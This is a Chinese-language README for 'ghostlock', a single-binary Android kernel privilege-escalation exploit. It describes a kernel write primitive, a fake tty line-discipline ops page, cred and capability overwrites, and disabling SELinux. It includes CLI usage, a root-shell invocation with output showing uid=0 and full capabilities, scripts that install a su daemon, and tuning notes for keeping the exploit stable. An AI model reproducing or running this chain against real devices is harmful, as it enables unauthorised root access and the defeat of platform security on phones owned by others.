# gl/ —— ghostlock 单二进制多模块实现

> 目的：把原先三个互相 `popen`/`exec` 的二进制（`ghostlock_v70i5` / `ghostlock_v78` /
> `ldisc_probe`）合并成**一个进程内可复用的库 + 一个 CLI**。
> 设计背景与收益见 `../../skills/references/13-c-arch-refactor.md`。

## 目录

```
gl/
├── Makefile              交叉编译（NDK r24）/ host 自测 / md5 / disasm
├── include/
│   ├── gl_config.h      ★唯一配置入口：内核偏移/cred 布局/cap 掩码/假对象地址/时间预算
│   ├── gl_common.h       唯一常量来源（地址、偏移、掩码、时间预算）
│   ├── gl_log.h          统一日志（终端 + GL_LOGDIR 文件，panic 前必落盘）
│   ├── gl_prim.h         零写原语接口
│   ├── gl_ldisc.h        ldisc 通道接口
│   └── gl_cred.h         提权链接口
└── src/
    ├── main.c            子命令分发 + 旧名字兼容（argv[0] 分派）
    ├── gl_log.c
    ├── gl_prim.c         写原语：fork 子进程做 futex 环，父进程轮询指纹
    ├── gl_ldisc.c        假 ops 页 / TIOCSETD / leak（三份重复实现合并为一份）
    └── gl_cred.c         排空 → 候选扫描 → 三写 → 身份变更 → exec
```

## 构建

```sh
make                 # → build/ghostlock（aarch64，动态 PIE）
make NDK=/path/ndk   # 指定 NDK
make check           # 主机编译 + CLI 自检（只验 CLI，不能跑利用）
make md5             # 登记用
make disasm          # 反汇编核对（例如 unsetenv/setuid 的调用顺序）
```

## CLI

```
ghostlock write <addr> <val>        零写原语，单次。退出码 0=命中 1=未命中 2=失败
ghostlock ldisc <slide> [--leak]    ldisc 通道 + 泄漏演示
ghostlock cred <slide> [-- cmd...]  完整提权链
ghostlock selinux <se> on|off       selinux_enforcing 两步整形
ghostlock capeff                    打印本进程 CapEff
ghostlock version | -h
```

旧名字兼容（符号链接即可，脚本零改动）：
```sh
ln -sf ghostlock ghostlock_v70i5     # argv[0] 含 v70i5 ⇒ write 模式
ln -sf ghostlock ghostlock_v78       # argv[0] 含 v78   ⇒ cred  模式
ln -sf ghostlock ldisc_probe         # argv[0] 含 ldisc ⇒ ldisc 模式
```

## 安全阀

`slide` 被直接当作内核地址的加数用，输错一个字符就是往野地址写 8 字节 ⇒ 必 panic
（实测：误传 `0xdeadbeef` 直接把设备写崩）。所以 `cred` / `ldisc` 入口都有
`slide_sane()`：**非 0、2MB 对齐、< 4GB**，任一不满足就拒绝执行。

## 合并时踩到的 4 个坑（改动前必读）

旧版之所以"看起来没问题"，是因为 ops 页和假对象分属两个进程。合并成单进程后：

1. **Q 页被两种用途抢占**：`build_fakes()` 会 `memset(Q,0,0x1000)`，而 Q 同时是
   假 ops 页 ⇒ ops 被清零 ⇒ `read()` 走 `ops->read=NULL` ⇒ panic。
   → 解决：ops 页独立成 `GL_OPS_PAGE`（`0x10005000`）。
2. **ops 页不能落在写原语的 `MAP_FIXED` 区间**：`gl_write` 每次把
   `[T_ADDR, T_ADDR+0x4000)` 重映射成 memfd，ops 页若在其中会被一起换掉（即使分页）。
   → 解决：ops 页放在 T 区之外。
3. **ops 页必须是 `MAP_SHARED`(memfd)**：它同时充当写原语的"值页"，内核写路径会
   `*(value+8)=R`；若 fork 后是 COW 私有页，原子上下文里 COW fault 无法服务 ⇒ oops。
4. **不能给"已映射"的值页直接跳过重映射**：旧版靠"重新映射成共享页"来保证可写性；
   合并后若简单跳过，会把 COW 私有页留给子进程。现在的做法是：值页已映射**且**
   本来就是共享页（ops 页即是）才跳过。

## 当前状态

**✅ 完整链已在设备跑通（连续 3 次成功，md5 `7b768f27…`）**

```
ghostlock cred <slide> -- /system/bin/sh -c 'id; grep ^CapEff /proc/self/status'
→ ★★★ 命中 k=+1/k=+4 cred=0xffffffc0…
→ setgroups(0)=0  setgid(0)=0  setuid(0)=0  uid=0(root) gid=0(root)
→ CapEff: 00000000102d30ff
```

- 编译零警告（`-Wall -Wextra`）。
- CLI / 参数校验 / 旧名字分派 / `slide_sane()` 安全阀：设备实测通过。
- 一键验证脚本：`./gltest.sh [--push]`（自动等设备 → 关 SELinux → 取 dmesg 真值算 slide
  → 跑 cred → 打印判据与设备状态）。

### 脚本已接入（2026-10-24）

`00` / `01` / `02` 启动时解析 `GL_BIN=$BIN_DIR/ghostlock`，存在即走子命令模式
（`write` / `ldisc` / `cred`），否则回退旧三件套。（旧 mount-su 组件已移除；现由 APatch 方案接管。）
端到端实测：

| 场景 | 结果 |
|---|---|
| adb 域 `./03.run.sh mount start` | ✅ 21s，daemon 起来，裸 `su` → `uid=0(root) CapEff=0x102d30ff` |
| adb 域 `./03.run.sh off` | ✅ 35s，Enforcing / 无挂载 / 原 4 文件回来 |
| Termux 域 `./termux_run.sh` | ✅ `rc=0`，`su -c id` → uid=0 |
| Termux 域 `./main/03.run.sh off` | ✅ `rc=0`，客观状态经 adb 侧确认为 Enforcing |

## 移植时踩到的 6 个坑（都比"内存映射"更隐蔽，改动前必读）

前 4 个是内存映射冲突（见上节）；另外 3 个是**时序/判据**问题：

5. **子进程不要 close 继承来的 ptmx**：该 tty 的 ldisc 已是 20（指向用户态假 ops 页），
   在子进程里 close 会走 tty 释放路径去访问假 ops 页 ⇒ oops。
   **不关是安全的**：父进程仍持有引用，tty 不会真正释放。旧版（v78 + popen）正是如此。
6. **命中后不能立刻 `kill` 子进程**：`T0==0x10001` 只表示执行到了 `_raw_spin_trylock`，
   **真正的写（`rb_erase` 的 `*(R)=stamp`）发生在其后**；此时 SIGKILL 会腰斩内核操作 ⇒ panic。
   旧版靠父进程 `sleep(8)` 等它做完；现在改成"等子进程自然退出，最多 2s"。
7. **写原语的返回值不可全信，要用端到端判据**：
   · `T1==target`（rb_root=target）**有假阴性**——实测 T1≠target 时写也可能成功
     （cred 三写那几次 CapEff 读回证明写进去了）；
   · 反过来 `T0` 命中也可能把目标写成内核指针（ldisc 那次 `TIOCGETD` 读出垃圾 num=1）。
   ⇒ ldisc 用 `TIOCSETD 成功 && TIOCGETD==20`，cred 用 `CapEff 读回 == 掩码`，
     都不能只看写原语的返回值。

## 与旧二进制的关系

`src/ghostlock_v70i5.c` / `ghostlock_v78.c` / `ldisc_probe.c` **保留不动**，
`src/build.sh` 继续产出它们 ⇒ 出问题可立即回退。等 `cred` 验收通过后再删旧实现。
